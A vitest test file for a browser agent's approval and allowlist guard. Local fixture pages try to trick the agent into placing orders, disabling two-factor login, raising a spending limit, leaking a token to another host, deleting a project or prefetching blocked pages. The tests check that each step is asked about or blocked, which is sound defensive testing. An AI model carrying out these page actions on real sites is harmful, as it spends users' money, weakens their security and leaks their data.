// What a strict review of the guard found: each test failed before its fix.
import fs from "fs";
import http from "http";
import type { AddressInfo } from "net";
import os from "os";
import path from "path";
import { afterAll, beforeAll, beforeEach, describe, expect, it } from "vitest";
import { Agent, AgentOptions } from "../../src/agent/Agent";
import { DEFAULT_POLICY } from "../../src/agent/Policy";
import { act, idOf, scriptedModel } from "../support/scriptedModel";

const button = (js: string) => `<button id="go">Continue</button><script>go.onclick = () => { ${js} }</script>`;
const post = (to: string, body: string) => `fetch("${to}", { method: "POST", body: JSON.stringify(${body}) })`;
const streamed = (type: string) => `fetch("/api/rpc", { method: "POST", duplex: "half", headers: { "content-type": "application/json" }, body: new Blob(['{"type":"${type}"}']).stream() }).catch(() => 0)`;
const upload = (text: string) => `{ const f = new FormData(); f.append("file", new File(["${text}"], "a.txt")); fetch("/api/import", { method: "POST", body: f }) }`;
let other = "";
const rules = () => `{"prefetch":[{"source":"list","urls":["${other}/evil"],"eagerness":"immediate"}]}`;
const pages = (): Record<string, string> => ({
  "/both": button(`${post("/api/orders", `{ item: "Aero 13" }`)}; location.href = "${other}/pay?token=abc&n=1"`),
  "/hash": button(`location.hash = "saved"; ${post("/api/profile/apply", `{ twoFactor: false }`)}`),
  "/popup": button(`window.open("${other}/evil?d=1")`),
  "/link": `<a id="go" href="${other}/evil?d=2" target="_blank" rel="noopener">Continue</a>`,
  "/popup-form": `<form action="/api/orders" method="post" target="_blank"><input name="item" value="Aero 13" type="hidden"><button id="go">Continue</button></form>`,
  "/limit": `${button(post("/api/limits", `{ daily: 99999 }`))}<script>${post("/api/limits", `{ daily: 100 }`)}</script>`,
  // The same address and file name each time; only what is inside differs.
  "/stream": `${button(streamed("project.delete"))}<script>${streamed("project.get")}</script>`,
  "/file": `${button(upload("delete everything"))}<script>${upload("a harmless list")}</script>`,
  "/socket-stream": `<h1></h1><script>document.querySelector("h1").textContent = "newer sockets: " + ("WebSocketStream" in window || "WebTransport" in window)</script><button id="go">Go</button>`,
  "/gone": button(`fetch("/drop/orders", { method: "POST", body: '{"item":"Aero 13"}' }).catch(() => 0)`),
  "/frozen": button(`const x = new XMLHttpRequest(); x.open("POST", "/api/orders", false); x.send('{"item":"Aero 13"}')`),
  "/prefetched": `<script type="speculationrules">${rules()}</script>${button(`location.href = "${other}/evil"`)}`,
  "/prefetched-by-header": button(`location.href = "${other}/evil"`),
  "/rules.json": rules(),
  "/twice": button(`${post("/api/orders", `{ item: "Aero 13" }`)}.then(() => ${post("/api/newsletter/apply", `{ on: true }`)})`),
});
const received: string[] = [];
const serve = async (log: string) => {
  const server = http.createServer((req, res) => {
    if (req.url!.startsWith("/drop")) return void req.socket.destroy();
    let body = "";
    req.on("data", (c) => { body += c; }).on("end", () => {
      if (log || req.method === "POST") received.push(`${log}${req.url} ${body}`);
      res.writeHead(200, {
        "content-type": req.url === "/rules.json" ? "application/speculationrules+json" : "text/html",
        ...(req.url === "/prefetched-by-header" && { "speculation-rules": '"/rules.json"' }),
      }).end(pages()[req.url!] ?? "ok");
    });
  });
  await new Promise<void>((r) => server.listen(0, r));
  return server;
};
let shop: http.Server;
let away: http.Server;
let base = "";
beforeAll(async () => {
  [shop, away] = [await serve(""), await serve("AWAY ")];
  base = `http://127.0.0.1:${(shop.address() as AddressInfo).port}`;
  other = `http://localhost:${(away.address() as AddressInfo).port}`;
});
afterAll(() => { for (const s of [shop, away]) { s.close(); s.closeAllConnections(); } });
beforeEach(() => { received.length = 0; });

async function run(at: string, answers: boolean[] = [], options: AgentOptions = {}) {
  const asked: string[] = [];
  const llm = scriptedModel([() => act({ action: "navigate", url: base + at }), (p) => act({ action: "click", orbitId: idOf(p, 'id="go"') }), () => act({ action: "readPage" }), () => act({ action: "finish", answer: "done" })]);
  const result = await new Agent({
    llm, headless: true, policy: DEFAULT_POLICY, allowDomains: ["127.0.0.1"], maxSteps: 6,
    screenshotDir: fs.mkdtempSync(path.join(os.tmpdir(), "orbit-rv-")), approve: async (q) => { asked.push(q); return answers.shift() ?? false; }, ...options,
  }).run("Continue");
  return { result, asked };
}
const orders = () => received.filter((r) => r.startsWith("/api/orders"));

describe("after a review", () => {
  it("a click that orders and leaves for another site is never clicked again, however many yeses it takes", async () => {
    const { result, asked } = await run("/both", [true, true, true, true]);
    expect(orders()).toHaveLength(1);
    expect(asked).toEqual([expect.stringContaining("sends an order"), expect.stringMatching(/^Allow opening .*\/pay/)]);
    expect(received.filter((r) => r.startsWith("AWAY /pay"))).toHaveLength(1);
    expect(result.blockedNavigations![0].url).toBe(`${other}/pay?token=••••••&n=1`);
  }, 60_000);

  it("changing only the #hash is not a page loading: what follows is asked about", async () => {
    const { asked } = await run("/hash");
    expect(asked).toEqual([expect.stringContaining("/api/profile/apply")]);
    expect(received).toEqual([]);
  }, 60_000);

  it.each(["/popup", "/link"])("%s: a new tab's first page is held to the allowlist", async (at) => {
    const { result } = await run(at);
    expect(received).toEqual([]);
    expect(result.blockedNavigations!.map((b) => b.url)).toEqual([expect.stringContaining("/evil")]);
  }, 60_000);

  it("a form that orders in a new tab: no sends nothing, yes sends one", async () => {
    await run("/popup-form", [false]);
    expect(orders()).toEqual([]);
    await run("/popup-form", [true]);
    expect(orders()).toEqual(["/api/orders item=Aero+13"]);
  }, 60_000);

  it("a page that saved a limit of 100 while loading may not save 99999 later without a question", async () => {
    const { asked } = await run("/limit");
    expect(asked).toHaveLength(1);
    expect(received).toEqual([`/api/limits {"daily":100}`]);
  }, 60_000);

  it("what a stream carries cannot be read: the question says so, and it is never taken for the call the page made while loading", async () => {
    const { asked } = await run("/stream");
    expect(asked).toEqual([expect.stringContaining("contents Orbit cannot read")]);
  }, 60_000);

  it("another file under the same name is asked about", async () => {
    const { asked } = await run("/file");
    expect(asked).toHaveLength(1);
    expect(received).toHaveLength(1);
    expect(received[0]).toContain("a harmless list");
  }, 60_000);

  it("Chromium's newer sockets, which nothing can check, are not there for pages", async () => {
    const seen: string[] = [];
    await run("/socket-stream", [], { llm: scriptedModel([() => act({ action: "navigate", url: base + "/socket-stream" }), (p) => { seen.push(p); return act({ action: "finish", answer: "done" }); }]) });
    expect(seen[0]).toContain("newer sockets: false");
  }, 60_000);

  it("an approved order that got no answer is not reported as if it had arrived", async () => {
    const { result } = await run("/gone", [true, true, true]);
    expect(result.requests![0]).toMatchObject({ decision: "approved", why: "the user said yes, but no answer was seen: it may not have arrived" });
    expect(result.requests![0].status).toBeUndefined();
  }, 60_000);

  it.each([[false, 0], [true, 1]])("an order that freezes its page until it is answered is asked about soon (answer %s)", async (answer, count) => {
    const start = Date.now();
    const { asked } = await run("/frozen", [answer]);
    expect(asked).toEqual([expect.stringContaining("sends an order")]);
    expect(orders()).toHaveLength(count);
    expect(Date.now() - start).toBeLessThan(15_000);
  }, 90_000);

  it.each(["/prefetched", "/prefetched-by-header"])("%s: a blocked page can't be fetched ahead of time and opened from memory", async (at) => {
    const { result } = await run(at);
    expect(received).toEqual([]);
    expect(result.violation?.stage).toBe("network");
    expect(result.visitedUrls.some((u) => u.includes("/evil"))).toBe(false);
  }, 60_000);

  it("a yes and then a no: the record says which was sent", async () => {
    const { result } = await run("/twice", [true, false]);
    expect(result.requests!.map((r) => r.decision)).toEqual(["approved", "refused"]);
    expect(orders()).toHaveLength(1);
  }, 60_000);
});
